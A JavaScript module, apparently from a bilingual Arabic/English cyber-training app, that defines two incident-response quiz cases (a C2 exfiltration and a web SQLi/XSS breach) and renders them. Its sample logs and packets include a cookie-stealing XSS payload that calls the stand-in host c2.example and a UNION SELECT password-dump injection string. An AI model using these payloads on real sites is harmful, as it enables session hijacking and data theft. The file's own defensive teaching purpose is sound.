import { el, clearElement } from '../core/dom.js';
import { createIcon, refreshIcons } from '../core/icons.js';
import { getSession, recordLearningAction } from '../core/dataStore.js';

const SOC_STORAGE_PREFIX = 'cyber_lab_soc_cases_v1';

const INCIDENT_CASES = [
  {
    id: 'inc-endpoint-c2',
    code: 'INC-2026-041',
    severity: 'CRITICAL',
    severityTone: 'danger',
    xp: 60,
    icon: 'shield-alert',
    ar: {
      title: 'القضية 01: تسريب بيانات من جهاز موظف (C2 Beacon)',
      category: 'حوادث الأجهزة والشبكة',
      brief: 'الساعة 02:14 فجرًا: رصد نظام SIEM اتصالًا دوريًا مشبوهًا من جهاز قسم المحاسبة (10.20.4.18) نحو عنوان خارجي غريب.',
      takeaways: [
        'لا تُطفئ الجهاز فورًا عند الاشتباه في اختراق نشط حتى لا تضيع أدلة الذاكرة (RAM).',
        'اعزل الجهاز عن الشبكة أولًا عبر EDR/Switch لمنع الحركة الجانبية.',
        'افحص حزم الشبكة والمنافذ غير القياسية (مثل 4444) لرصد قناة التحكم (C2).'
      ]
    },
    en: {
      title: 'Case 01: Workstation Data Exfiltration (C2 Beacon)',
      category: 'Endpoint & Network IR',
      brief: '02:14 AM: SIEM triggered a high-severity alert showing periodic outbound beacons from Accounting PC (10.20.4.18) to an external IP.',
      takeaways: [
        'Never power off an actively compromised host immediately—you will wipe volatile RAM artifacts.',
        'Isolate the workstation on the network first to halt lateral movement.',
        'Inspect packet telemetry and non-standard ports (like 4444) to identify C2 channels.'
      ]
    },
    steps: [
      {
        stageAr: 'المرحلة 1: الفرز الأولي (Triage)',
        stageEn: 'Stage 1: Alert Triage',
        artifactType: 'siem',
        artifactTitleAr: 'سجلات نظام SIEM وعمليات الجهاز',
        artifactTitleEn: 'SIEM Logs & Process Tree',
        logs: [
          { sev: 'WARN', text: '02:11:04 | host=ACC-PC-18 | proc=winword.exe spawned cmd.exe' },
          { sev: 'CRIT', text: '02:12:19 | host=ACC-PC-18 | proc=svchost_upd.exe (unsigned) -> 198.51.100.77:4444' },
          { sev: 'CRIT', text: '02:14:02 | host=ACC-PC-18 | outbound_bytes=48.2MB (anomalous off-hours transfer)' }
        ],
        promptAr: 'العملية غير الموقّعة `svchost_upd.exe` لا تزال تعمل في الذاكرة (RAM) وترسل بيانات للخارج. ما أول إجراء احترافي تتخذه؟',
        promptEn: 'Unsigned process `svchost_upd.exe` is still running in RAM and transferring data outbound. What is your first action?',
        options: [
          {
            ar: 'فصل كابل الكهرباء وإعادة تشغيل الجهاز فورًا',
            en: 'Pull the power plug and reboot immediately',
            scoreDelta: -20,
            correct: false,
            feedbackAr: 'قرار غير مثالي: إعادة التشغيل مسحت أدلة الذاكرة العشوائية (RAM) ومفاتيح فك التشفير قبل حفظها!',
            feedbackEn: 'Suboptimal: Rebooting wiped volatile RAM evidence and active network handles before capture.'
          },
          {
            ar: 'عزل الجهاز عن الشبكة عبر أداة EDR مع إبقائه يعمل لحفظ أدلة الـ RAM',
            en: 'Network-isolate the host via EDR while keeping it powered on to preserve RAM',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'ممتاز! العزل الشبكي أوقف تسريب البيانات فورًا وحفظ كل الأدلة الجنائية في الذاكرة للفحص.',
            feedbackEn: 'Spot on! Network isolation halted exfiltration while preserving forensic RAM artifacts.'
          },
          {
            ar: 'تجاهل التنبيه حتى يبدأ الدوام الصباحي',
            en: 'Snooze the alert until morning shift',
            scoreDelta: -30,
            correct: false,
            feedbackAr: 'خطر كبير: تأخير الاستجابة يمنح المهاجم وقتًا للتوسع نحو الخوادم المالية (Lateral Movement).',
            feedbackEn: 'Critical risk: Delaying containment lets the attacker move laterally to core finance servers.'
          }
        ]
      },
      {
        stageAr: 'المرحلة 2: تحليل حزم الشبكة (Mini Wireshark)',
        stageEn: 'Stage 2: Packet Inspection',
        artifactType: 'packets',
        artifactTitleAr: 'التقاط حزم الشبكة (اضغط على كل حزمة للفحص)',
        artifactTitleEn: 'Captured Network Frames (Click a row to inspect)',
        packets: [
          { no: 1, src: '10.20.4.18', dst: '10.20.0.53', proto: 'DNS', port: '53', info: 'Standard query A internal.corp', payload: 'Query: internal.corp -> 10.20.0.10 (Normal corporate DNS)' },
          { no: 2, src: '10.20.4.18', dst: '203.0.113.10', proto: 'TLSv1.3', port: '443', info: 'Encrypted HTTPS session', payload: 'TLS Application Data [Encrypted Ciphertext] (Legitimate cloud backup)' },
          { no: 3, src: '10.20.4.18', dst: '198.51.100.77', proto: 'TCP', port: '4444', info: 'BEACON + EXFIL_ZIP_STREAM', payload: 'POST /gate HTTP/1.1 | Host: 198.51.100.77:4444 | Data: payroll_2026.zip (Plaintext C2!)' },
          { no: 4, src: '10.20.4.18', dst: '10.20.0.12', proto: 'SMB', port: '445', info: 'Normal file share read', payload: 'SMB2 Read Request \\\\fileserver\\shared\\templates' }
        ],
        promptAr: 'افحص الحزم بالأعلى وحدد: ما هو مؤشر الاختراق (IOC) الحقيقي الذي يجب حظره على جدار الحماية؟',
        promptEn: 'Inspect the captured frames above: which IOC represents the true malicious C2 channel to block?',
        options: [
          {
            ar: 'حزمة 1: خادم DNS الداخلي 10.20.0.53:53',
            en: 'Frame 1: Internal DNS 10.20.0.53:53',
            scoreDelta: -20,
            correct: false,
            feedbackAr: 'خطأ: حظر خادم DNS الداخلي سيعطل الشبكة بالكامل عن جميع الموظفين!',
            feedbackEn: 'Wrong: Blocking internal DNS will take down name resolution across the entire office.'
          },
          {
            ar: 'حزمة 3: العنوان 198.51.100.77 عبر المنفذ غير القياسي 4444',
            en: 'Frame 3: External IP 198.51.100.77 on non-standard port 4444',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'تشخيص دقيق! الحزمة رقم 3 تهرب ملف payroll_2026.zip إلى عنوان خارجي عبر المنفذ 4444.',
            feedbackEn: 'Exact match! Frame 3 is exfiltrating payroll_2026.zip over raw TCP port 4444.'
          },
          {
            ar: 'حزمة 2: اتصال TLS 1.3 على المنفذ 443',
            en: 'Frame 2: Encrypted TLS 1.3 on port 443',
            scoreDelta: -10,
            correct: false,
            feedbackAr: 'راجع الحزمة 3: المنفذ 443 هنا متصل بخادم النسخ الاحتياطي السليم، بينما التسريب يحدث في الحزمة 3.',
            feedbackEn: 'Look at Frame 3: port 443 here is legitimate cloud backup; the leak is happening in Frame 3.'
          }
        ]
      },
      {
        stageAr: 'المرحلة 3: الاحتواء الشامل (Containment)',
        stageEn: 'Stage 3: Full Containment',
        artifactType: 'siem',
        artifactTitleAr: 'تقرير الفحص الجنائي المبدئي',
        artifactTitleEn: 'Preliminary Triage Findings',
        logs: [
          { sev: 'INFO', text: 'SHA-256(svchost_upd.exe) = e9a1c4...7b22 (Known Trojan Dropper)' },
          { sev: 'WARN', text: 'User account: accountant_03 (had local admin privileges!)' },
          { sev: 'WARN', text: 'Phishing email found in mailbox: invoice_urgent.docm' }
        ],
        promptAr: 'اتضح أن المهاجم استغل مرفق بريد وحصل على جلسة حساب المحاسب. ما خطوة الاحتواء المتكاملة الصحيحة؟',
        promptEn: 'The attacker used a malicious attachment and compromised accountant_03. What is the complete containment step?',
        options: [
          {
            ar: 'حظر 198.51.100.77 + تعليق جلسات accountant_03 وتغيير كلمة السر + فحص باقي الأجهزة ببصمة SHA-256',
            en: 'Block 198.51.100.77 + revoke accountant_03 sessions & reset creds + hunt SHA-256 across fleet',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'عمل احترافي متكامل! أغلقت الاتصال، أبطلت جلسات الحساب المخترق، وتأكدت من عدم إصابة أجهزة أخرى.',
            feedbackEn: 'Textbook response! You cut C2, invalidated stolen tokens, and swept the fleet for the hash.'
          },
          {
            ar: 'حذف الإيميل فقط وترك الحساب والجهاز متصلين بالشبكة',
            en: 'Delete only the phishing email and leave account active',
            scoreDelta: -25,
            correct: false,
            feedbackAr: 'غير كافٍ: الملف الخبيث نُفّذ بالفعل وحصل على صلاحيات، وحذف الإيميل وحده لا يطرد المهاجم.',
            feedbackEn: 'Insufficient: Malware already executed; deleting the email does not evict active persistence.'
          },
          {
            ar: 'إعطاء كل الموظفين صلاحية Local Admin لتسهيل العمل',
            en: 'Grant Local Admin rights to all staff',
            scoreDelta: -25,
            correct: false,
            feedbackAr: 'كارثة أمنية: صلاحيات المدير على أجهزة الموظفين تسهّل انتشار البرمجيات الخبيثة.',
            feedbackEn: 'Security mistake: Local Admin on user PCs drastically increases malware blast radius.'
          }
        ]
      },
      {
        stageAr: 'المرحلة 4: التحصين ومنع التكرار (Hardening)',
        stageEn: 'Stage 4: Post-Incident Hardening',
        artifactType: 'siem',
        artifactTitleAr: 'فجوات الأمان المكتشفة بعد الحادث',
        artifactTitleEn: 'Root-Cause Security Gaps',
        logs: [
          { sev: 'WARN', text: 'Gap 1: Macros enabled in Office attachments from external senders' },
          { sev: 'WARN', text: 'Gap 2: Workstation had unrestricted outbound traffic on port 4444' },
          { sev: 'WARN', text: 'Gap 3: User logged in without hardware/app MFA' }
        ],
        promptAr: 'لإغلاق الحادث نهائيًا ومنع تكراره، أي حزمة ضوابط وقائية توصي بتطبيقها؟',
        promptEn: 'To close the incident permanently and prevent recurrence, which set of defenses do you enforce?',
        options: [
          {
            ar: 'تطبيق أقل صلاحية (Least Privilege) + حظر المنافذ الخارجة غير اللازمة + تعطيل Macros + تفعيل MFA',
            en: 'Enforce Least Privilege + Egress firewall filtering + Block external Macros + Enable MFA',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'دفاع متعدد الطبقات مثالي! كده أغلقت ثغرة الدخول، ومنعت الصلاحيات الواسعة، وقيدت الخروج المشبوه.',
            feedbackEn: 'Ideal Defense-in-Depth! You closed initial access, privilege abuse, and rogue egress.'
          },
          {
            ar: 'منع الموظفين من استخدام البريد الإلكتروني نهائيًا',
            en: 'Shut down corporate email completely',
            scoreDelta: -15,
            correct: false,
            feedbackAr: 'هذا يضرب ركن التوافر (Availability) ويعطل الشركة بدل تأمين البريد بالضوابط الذكية.',
            feedbackEn: 'Breaks Availability! Security enables safe business rather than shutting it down.'
          },
          {
            ar: 'الاعتماد على كلمة مرور من 6 أرقام فقط',
            en: 'Rely on 6-digit passwords only',
            scoreDelta: -20,
            correct: false,
            feedbackAr: 'ضعيف جدًا وسهل الكسر بـ Brute Force.',
            feedbackEn: 'Far too weak against automated guessing.'
          }
        ]
      }
    ]
  },
  {
    id: 'inc-web-breach',
    code: 'INC-2026-042',
    severity: 'HIGH',
    severityTone: 'amber',
    xp: 60,
    icon: 'globe',
    ar: {
      title: 'القضية 02: اختراق تطبيق الويب وواجهة الـ API',
      category: 'حوادث تطبيقات الويب',
      brief: 'اشتكى مستخدمون من ظهور نوافذ غريبة في صفحة البحث بالمتجر مع ارتفاع مفاجئ في أخطاء قاعدة البيانات (HTTP 500).',
      takeaways: [
        'أخطاء SQL المتكررة مع أقواس ورموز مثل UNION SELECT في سجلات الويب تعني محاولة SQL Injection نشطة.',
        'ظهور <script> أو onerror= في معاملات البحث يشير إلى هجوم XSS يستهدف زوار الموقع.',
        'احتواء حوادث الويب يجمع بين تفعيل قواعد WAF فورًا وترقيع الكود (Prepared Statements + Escaping).'
      ]
    },
    en: {
      title: 'Case 02: Web App & API Exploitation',
      category: 'Web Application IR',
      brief: 'Users report strange popups on the store search page alongside a sudden spike in database HTTP 500 errors.',
      takeaways: [
        'Repeated HTTP 500 errors paired with UNION SELECT in access logs signal active SQL Injection.',
        '<script> or onerror= in query strings indicates Reflected/Stored XSS targeting visitors.',
        'Web incident response pairs immediate WAF mitigation with root-cause code fixes.'
      ]
    },
    steps: [
      {
        stageAr: 'المرحلة 1: قراءة سجلات الخادم (Access Logs)',
        stageEn: 'Stage 1: Inspect Web Access Logs',
        artifactType: 'siem',
        artifactTitleAr: 'سجلات خادم الويب (Nginx Access Log)',
        artifactTitleEn: 'Web Server Logs (Nginx)',
        logs: [
          { sev: 'INFO', text: '192.0.2.15    | GET /products?cat=laptops             -> 200 OK' },
          { sev: 'CRIT', text: '203.0.113.88  | GET /products?cat=1\' UNION SELECT 1,pass FROM users-- -> 500 ERR' },
          { sev: 'CRIT', text: '203.0.113.88  | POST /comment body="<img src=x onerror=fetch(...)>" -> 201 OK' }
        ],
        promptAr: 'بناءً على سطور السجل بالأعلى، ما الثغرتان اللتان يحاول العنوان `203.0.113.88` استغلالهما؟',
        promptEn: 'Based on the access log lines above, which two vulnerabilities is `203.0.113.88` exploiting?',
        options: [
          {
            ar: 'ثغرة حقن SQL (SQLi) في البحث + ثغرة XSS في التعليقات',
            en: 'SQL Injection (SQLi) in search + Cross-Site Scripting (XSS) in comments',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'تحليل سليم 100%! السطر الثاني يحقن UNION SELECT في SQL، والثالث يحقن <img onerror> لسرقة جلسات الزوار.',
            feedbackEn: '100% accurate! Line 2 attempts UNION SQLi and Line 3 stores an XSS payload.'
          },
          {
            ar: 'هجوم DDoS فقط وتعطل كابل الإنترنت',
            en: 'DDoS flood and broken fiber cable only',
            scoreDelta: -20,
            correct: false,
            feedbackAr: 'انظر للحمولات داخل الطلبات: وجود UNION SELECT و<img onerror> واضح جدًا.',
            feedbackEn: 'Inspect the payloads carefully: UNION SELECT and <img onerror> clearly show SQLi + XSS.'
          },
          {
            ar: 'تحديث روتيني من محرك البحث Googlebot',
            en: 'Routine Googlebot search indexing',
            scoreDelta: -25,
            correct: false,
            feedbackAr: 'غير صحيح! محركات البحث لا ترسل أوامر استخراج كلمات المرور أو سكربتات XSS.',
            feedbackEn: 'Incorrect! Search crawlers never send password-dumping SQL or XSS payloads.'
          }
        ]
      },
      {
        stageAr: 'المرحلة 2: فحص حزم وترويسات الطلب',
        stageEn: 'Stage 2: Header & Session Inspection',
        artifactType: 'packets',
        artifactTitleAr: 'حزم HTTP الملتقطة أمام خادم التطبيق',
        artifactTitleEn: 'Captured HTTP Frames',
        packets: [
          { no: 1, src: '192.0.2.15', dst: '10.10.1.8', proto: 'HTTPS', port: '443', info: 'GET /api/me (Valid Session)', payload: 'Cookie: sid=98ac12f; HttpOnly; Secure; SameSite=Strict' },
          { no: 2, src: '203.0.113.88', dst: '10.10.1.8', proto: 'HTTP', port: '443', info: 'POST /comment [XSS PAYLOAD]', payload: 'Body: <img src=x onerror=fetch("https://c2.example?k="+document.cookie)>' },
          { no: 3, src: '10.10.1.8', dst: '10.10.2.20', proto: 'SQL', port: '3306', info: 'Raw SQL Query Concat', payload: "SELECT * FROM products WHERE cat='1' UNION SELECT 1,pass FROM users--'" }
        ],
        promptAr: 'لاحظ الحزمة رقم 2 و3: لماذا استطاع سارق الـ XSS قراءة `document.cookie` لو لم يكن الكوكي محميًا؟',
        promptEn: 'Look at Frames 2 & 3: why could an XSS script read `document.cookie` on an unprotected session?',
        options: [
          {
            ar: 'بسبب غياب علم HttpOnly من الكوكي وغياب ترويسة CSP',
            en: 'Because the HttpOnly cookie flag and CSP header were missing',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'ممتاز! علم HttpOnly يمنع JavaScript تمامًا من قراءة كوكي الجلسة، وCSP تمنع إرسال البيانات لمواقع خارجية.',
            feedbackEn: 'Exactly! HttpOnly blocks JS from reading session cookies, and CSP restricts outbound script destinations.'
          },
          {
            ar: 'بسبب استخدام خط Cairo في الموقع',
            en: 'Because of the website font family',
            scoreDelta: -15,
            correct: false,
            feedbackAr: 'الخطوط لا علاقة لها بحماية الجلسات في المتصفح.',
            feedbackEn: 'Fonts have nothing to do with browser cookie security.'
          },
          {
            ar: 'لأن قاعدة البيانات تعمل على المنفذ 3306',
            en: 'Because the database runs on port 3306',
            scoreDelta: -15,
            correct: false,
            feedbackAr: 'المنفذ 3306 خاص بقاعدة البيانات الخلفية وليس بكوكيز المتصفح.',
            feedbackEn: 'Port 3306 is the database port, unrelated to browser `document.cookie` access.'
          }
        ]
      },
      {
        stageAr: 'المرحلة 3: الاحتواء الفوري (Emergency Mitigation)',
        stageEn: 'Stage 3: Emergency Mitigation',
        artifactType: 'siem',
        artifactTitleAr: 'حالة الحادث قبل التدخل',
        artifactTitleEn: 'Current Incident Status',
        logs: [
          { sev: 'CRIT', text: 'Stored XSS comment #812 still visible on /products' },
          { sev: 'WARN', text: 'WAF currently set to Detection-Only mode' },
          { sev: 'WARN', text: '3 admin sessions may have viewed the infected comment' }
        ],
        promptAr: 'ما أسرع خطوة احتواء لحماية الزوار والمديرين فورًا لحين تعديل الكود؟',
        promptEn: 'What is the fastest containment action to protect users and admins while developers patch the code?',
        options: [
          {
            ar: 'تفعيل وضع الحظر في WAF + حذف التعليق المصاب #812 + إبطال وتدوير جلسات المديرين',
            en: 'Switch WAF to Blocking mode + purge infected comment #812 + rotate admin sessions',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'قرار احتواء ممتاز! أوقفت الاستغلال المستمر وأبطلت أي جلسة ربما تسرّبت.',
            feedbackEn: 'Great containment! Stopped ongoing attacks and invalidated any potentially hijacked sessions.'
          },
          {
            ar: 'ترك التعليق المصاب حتى نهاية الأسبوع',
            en: 'Leave the infected comment live until the weekend',
            scoreDelta: -25,
            correct: false,
            feedbackAr: 'خطر: كل زائر يفتح الصفحة الآن سيتعرض لتنفيذ السكربت الضار.',
            feedbackEn: 'Dangerous: every visitor opening the page right now executes the malicious script.'
          },
          {
            ar: 'حذف قاعدة بيانات المنتجات كلها',
            en: 'Drop the entire products database',
            scoreDelta: -25,
            correct: false,
            feedbackAr: 'حذف البيانات يدمر التوافر (Availability) بلا داعٍ.',
            feedbackEn: 'Unnecessarily destroys Availability and business data.'
          }
        ]
      },
      {
        stageAr: 'المرحلة 4: الترقيع الجذري للكود (Root-Cause Fix)',
        stageEn: 'Stage 4: Permanent Code Remediation',
        artifactType: 'siem',
        artifactTitleAr: 'مراجعة الكود الخلفي والأمامي',
        artifactTitleEn: 'Backend & Frontend Review',
        logs: [
          { sev: 'WARN', text: 'Backend: "SELECT * FROM products WHERE cat=\'" + req.query.cat + "\'"' },
          { sev: 'WARN', text: 'Frontend: element.innerHTML = comment.body' }
        ],
        promptAr: 'كيف يغلق المطورون الثغرتين من الجذور قبل إعادة النشر؟',
        promptEn: 'How should developers permanently patch both vulnerabilities before redeploying?',
        options: [
          {
            ar: 'استخدام Prepared Statements في SQL + عرض التعليقات بـ textContent مع CSP و HttpOnly',
            en: 'Use SQL Prepared Statements + render comments via textContent with CSP & HttpOnly',
            scoreDelta: 0,
            correct: true,
            feedbackAr: 'حل جذري احترافي 100%! بذلك تنغلق ثغرتا SQLi و XSS نهائيًا.',
            feedbackEn: '100% solid permanent remediation! Both SQLi and XSS are permanently closed.'
          },
          {
            ar: 'إضافة تنبيه JavaScript فقط يطلب من المستخدم عدم كتابة رموز',
            en: 'Show a polite alert asking users not to type symbols',
            scoreDelta: -25,
            correct: false,
            feedbackAr: 'المهاجم يتجاهل التنبيهات ويرسل الطلبات مباشرة للخادم.',
            feedbackEn: 'Attackers bypass frontend prompts and send requests straight to the server.'
          },
          {
            ar: 'حفظ كلمات المرور في Base64',
            en: 'Encode passwords with Base64',
            scoreDelta: -20,
            correct: false,
            feedbackAr: 'Base64 ترميز سهل الفك ولا يحل مشاكل SQLi أو XSS.',
            feedbackEn: 'Base64 is trivial encoding and does not prevent SQLi or XSS.'
          }
        ]
      }
    ]
  }
];

function loadSocState() {
  const sess = getSession();
  const key = `${SOC_STORAGE_PREFIX}_${sess?.id || 'guest'}`;
  const fallback = { solvedIds: [], bestScores: {} };
  try {
    const raw = window.localStorage.getItem(key);
    const parsed = raw ? JSON.parse(raw) : {};
    return {
      key,
      data: {
        solvedIds: Array.isArray(parsed?.solvedIds) ? parsed.solvedIds : [],
        bestScores: parsed?.bestScores && typeof parsed.bestScores === 'object' ? parsed.bestScores : {}
      }
    };
  } catch {
    return { key, data: fallback };
  }
}

function saveSocState(key, data) {
  try {
    window.localStorage.setItem(key, JSON.stringify(data));
  } catch {}
}

export function createSocIncidentLab({ lang = 'ar', onStateChange } = {}) {
  const isAr = lang === 'ar';
  const nextArrow = isAr ? 'arrow-left' : 'arrow-right';

  let activeCaseId = INCIDENT_CASES[0].id;
  let stepIdx = 0;
  let score = 100;
  let selectedOptionIdx = null;
  let selectedPacketNo = 3;
  let completedScreen = false;
  const decisionLog = [];

  const root = el('div', { className: 'soc-lab-root', dir: isAr ? 'rtl' : 'ltr' });

  const resetCaseRun = (newCaseId = activeCaseId) => {
    activeCaseId = newCaseId;
    stepIdx = 0;
    score = 100;
    selectedOptionIdx = null;
    selectedPacketNo = 1;
    completedScreen = false;
    decisionLog.length = 0;
    draw();
  };

  const draw = () => {
    clearElement(root);
    const { key: storageKey, data: socData } = loadSocState();
    const activeCase = INCIDENT_CASES.find((c) => c.id === activeCaseId) || INCIDENT_CASES[0];
    const caseInfo = activeCase[lang] || activeCase.ar;
    const isCaseSolved = socData.solvedIds.includes(activeCase.id);

    const caseCards = el(
      'div',
      { className: 'soc-case-grid', role: 'tablist' },
      INCIDENT_CASES.map((c) => {
        const cInfo = c[lang] || c.ar;
        const active = c.id === activeCase.id;
        const done = socData.solvedIds.includes(c.id);
        const best = socData.bestScores[c.id];
        return el(
          'button',
          {
            type: 'button',
            role: 'tab',
            'aria-selected': active ? 'true' : 'false',
            className: active ? 'soc-case-card soc-case-card--active' : 'soc-case-card',
            onClick: () => resetCaseRun(c.id)
          },
          el(
            'div',
            { className: 'soc-case-card__top' },
            el('div', { className: 'cluster' }, el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--cyan text-mono' }, c.code), el('span', { className: `cyber-badge cyber-badge--${c.severityTone}` }, c.severity)),
            done
              ? el('span', { className: 'cyber-badge cyber-badge--success' }, `${best ?? 100}% ✓`)
              : el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--purple text-mono' }, `+${c.xp} XP`)
          ),
          el('strong', { className: 'soc-case-card__title' }, cInfo.title),
          el('span', { className: 'ret-note-text' }, cInfo.brief)
        );
      })
    );

    if (completedScreen) {
      const finalScore = Math.max(0, score);
      const grade = finalScore >= 90 ? 'S' : finalScore >= 75 ? 'A' : 'B';

      root.append(
        caseCards,
        el(
          'section',
          { className: 'cyber-card soc-closure-card' },
          el(
            'div',
            { className: 'soc-closure-head' },
            el('div', { className: 'soc-closure-icon' }, createIcon('shield-check')),
            el(
              'div',
              {},
              el('span', { className: 'cyber-badge cyber-badge--success' }, isAr ? 'تم إغلاق الحادث بنجاح' : 'Incident Closed & Secured'),
              el('h3', { className: 'ret-page-title', style: { marginTop: '0.35rem' } }, caseInfo.title)
            ),
            el('div', { className: 'soc-grade-pill' }, el('span', { className: 'ret-note-text' }, isAr ? 'التقييم' : 'Grade'), el('strong', { className: 'text-mono' }, `${grade} (${finalScore}%)`))
          ),
          el(
            'div',
            { className: 'p2-writeup-box' },
            el('strong', { className: 'p2-writeup-title' }, isAr ? 'أهم الدروس المستفادة من هذه القضية:' : 'Key Lessons Learned:'),
            el('ul', { className: 'attack-defense-list' }, caseInfo.takeaways.map((tk) => el('li', {}, tk)))
          ),
          el(
            'div',
            { className: 'soc-timeline-list' },
            decisionLog.map((d, i) =>
              el(
                'div',
                { className: d.correct ? 'soc-tl-row soc-tl-row--ok' : 'soc-tl-row soc-tl-row--warn' },
                createIcon(d.correct ? 'check' : 'info'),
                el('span', {}, `${i + 1}. ${d.stage}: `),
                el('strong', {}, d.choice)
              )
            )
          ),
          el(
            'div',
            { className: 'cyber-card__footer' },
            el('span', { className: 'cyber-badge cyber-badge--purple' }, isCaseSolved ? (isAr ? `مكتملة ✓ (+${activeCase.xp} XP)` : `Solved ✓ (+${activeCase.xp} XP)`) : `+${activeCase.xp} XP`),
            el(
              'div',
              { className: 'cluster' },
              el('button', { type: 'button', className: 'cyber-btn cyber-btn--ghost ret-btn', onClick: () => resetCaseRun(activeCase.id) }, createIcon('play'), el('span', {}, isAr ? 'إعادة التحقيق' : 'Replay Case')),
              el(
                'button',
                {
                  type: 'button',
                  className: 'cyber-btn cyber-btn--primary ret-btn',
                  onClick: () => {
                    const nextCase = INCIDENT_CASES.find((c) => c.id !== activeCase.id) || INCIDENT_CASES[0];
                    resetCaseRun(nextCase.id);
                  }
                },
                el('span', {}, isAr ? 'الانتقال للقضية التالية' : 'Next Incident Case'),
                createIcon(nextArrow)
              )
            )
          )
        )
      );
      refreshIcons();
      return;
    }

    const step = activeCase.steps[stepIdx] || activeCase.steps[0];
    const hasAnswered = selectedOptionIdx !== null;
    const chosenObj = hasAnswered ? step.options[selectedOptionIdx] : null;
    const scoreColor = score >= 85 ? '#10e88a' : score >= 60 ? '#ffb800' : '#ff4d6d';

    let artifactBody = null;
    if (step.artifactType === 'packets' && step.packets) {
      const selPkt = step.packets.find((p) => p.no === selectedPacketNo) || step.packets[0];
      artifactBody = el(
        'div',
        { className: 'soc-wireshark-box' },
        el(
          'div',
          { className: 'soc-pkt-table', dir: 'ltr' },
          step.packets.map((pkt) => {
            const isSel = pkt.no === selPkt.no;
            const isDanger = pkt.port === '4444' || pkt.info.includes('XSS');
            return el(
              'button',
              {
                type: 'button',
                className: isSel ? 'soc-pkt-row soc-pkt-row--active text-mono' : isDanger ? 'soc-pkt-row soc-pkt-row--warn text-mono' : 'soc-pkt-row text-mono',
                onClick: () => { selectedPacketNo = pkt.no; draw(); }
              },
              el('span', { className: 'soc-pkt-no' }, `#${pkt.no}`),
              el('span', { className: 'soc-pkt-proto' }, pkt.proto),
              el('span', { className: 'soc-pkt-addr' }, `${pkt.src} -> ${pkt.dst}:${pkt.port}`),
              el('span', { className: 'soc-pkt-info' }, pkt.info)
            );
          })
        ),
        el(
          'div',
          { className: 'soc-pkt-payload' },
          el('span', { className: 'ret-note-text' }, isAr ? `محتوى الحزمة #${selPkt.no}:` : `Frame #${selPkt.no} Payload:`),
          el('pre', { className: 'arsenal-code text-mono', dir: 'ltr' }, selPkt.payload)
        )
      );
    } else if (step.logs) {
      artifactBody = el(
        'div',
        { className: 'soc-logs-stack', dir: 'ltr' },
        step.logs.map((lg) =>
          el(
            'div',
            { className: `soc-log-line soc-log-line--${lg.sev.toLowerCase()} text-mono` },
            el('span', { className: 'soc-log-tag' }, lg.sev),
            el('span', { className: 'soc-log-msg' }, lg.text)
          )
        )
      );
    }

    const handlePickOption = (optIdx) => {
      if (hasAnswered) return;
      selectedOptionIdx = optIdx;
      const opt = step.options[optIdx];
      score = Math.max(0, Math.min(100, score + (opt.scoreDelta || 0)));
      decisionLog.push({
        stage: isAr ? step.stageAr : step.stageEn,
        choice: isAr ? opt.ar : opt.en,
        correct: opt.correct
      });
      draw();
    };

    const handleNextStep = () => {
      if (stepIdx < activeCase.steps.length - 1) {
        stepIdx += 1;
        selectedOptionIdx = null;
        selectedPacketNo = activeCase.steps[stepIdx]?.packets?.[0]?.no || 1;
        draw();
      } else {
        completedScreen = true;
        const firstSolve = !socData.solvedIds.includes(activeCase.id);
        if (firstSolve) socData.solvedIds.push(activeCase.id);
        const prevBest = Number(socData.bestScores[activeCase.id] || 0);
        socData.bestScores[activeCase.id] = Math.max(prevBest, score);
        saveSocState(storageKey, socData);

        if (firstSolve) {
          recordLearningAction({
            type: 'ctf',
            titleAr: `إغلاق قضية SOC: ${activeCase.ar.title}`,
            titleEn: `Closed SOC Incident: ${activeCase.en.title}`,
            xpGain: activeCase.xp
          });
          if (onStateChange) onStateChange();
        }
        draw();
      }
    };

    root.append(
      caseCards,
      el(
        'div',
        { className: 'soc-layout' },
        // Left: Evidence Panel
        el(
          'section',
          { className: 'cyber-card soc-evidence-card' },
          el(
            'div',
            { className: 'cyber-card__header' },
            el('div', { className: 'cyber-card__title-group' }, el('div', { className: 'cyber-card__icon' }, createIcon('activity')), el('div', {}, el('span', { className: 'ret-note-text' }, isAr ? activeCase.ar.category : activeCase.en.category), el('h3', { className: 'ret-section-heading' }, isAr ? step.artifactTitleAr : step.artifactTitleEn))),
            el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--neutral text-mono', style: { color: scoreColor, borderColor: scoreColor } }, `SOC Score: ${score}%`)
          ),
          el('div', { className: 'layer-progress-bar' }, el('div', { className: 'layer-progress-bar__fill', style: { width: `${score}%`, background: scoreColor } })),
          artifactBody
        ),

        // Right: Decision Console
        el(
          'section',
          { className: 'cyber-card soc-decision-card' },
          el(
            'div',
            { className: 'cyber-card__header' },
            el('span', { className: 'cyber-badge cyber-badge--purple' }, isAr ? step.stageAr : step.stageEn),
            el('bdi', { dir: 'ltr', className: 'ret-note-text text-mono' }, `${stepIdx + 1} / ${activeCase.steps.length}`)
          ),
          el(
            'div',
            { className: 'soc-steps-rail', 'aria-hidden': 'true' },
            activeCase.steps.map((_, i) =>
              el('span', { className: i < stepIdx ? 'soc-step-dot soc-step-dot--done' : i === stepIdx ? 'soc-step-dot soc-step-dot--active' : 'soc-step-dot' })
            )
          ),
          el('p', { className: 'p2-quiz-q-title' }, isAr ? step.promptAr : step.promptEn),
          el(
            'div',
            { className: 'p2-quiz-options', style: { gridTemplateColumns: '1fr' } },
            step.options.map((opt, idx) => {
              let cls = 'p2-quiz-opt';
              if (hasAnswered) {
                if (opt.correct) cls += ' p2-quiz-opt--correct';
                else if (idx === selectedOptionIdx) cls += ' p2-quiz-opt--wrong';
              }
              return el(
                'button',
                { type: 'button', className: cls, disabled: hasAnswered, onClick: () => handlePickOption(idx) },
                `${String.fromCharCode(65 + idx)}. ${isAr ? opt.ar : opt.en}`
              );
            })
          ),
          hasAnswered && chosenObj
            ? el(
                'div',
                { className: chosenObj.correct ? 'p2-quiz-explain p2-quiz-explain--ok' : 'p2-quiz-explain p2-quiz-explain--err', role: 'status' },
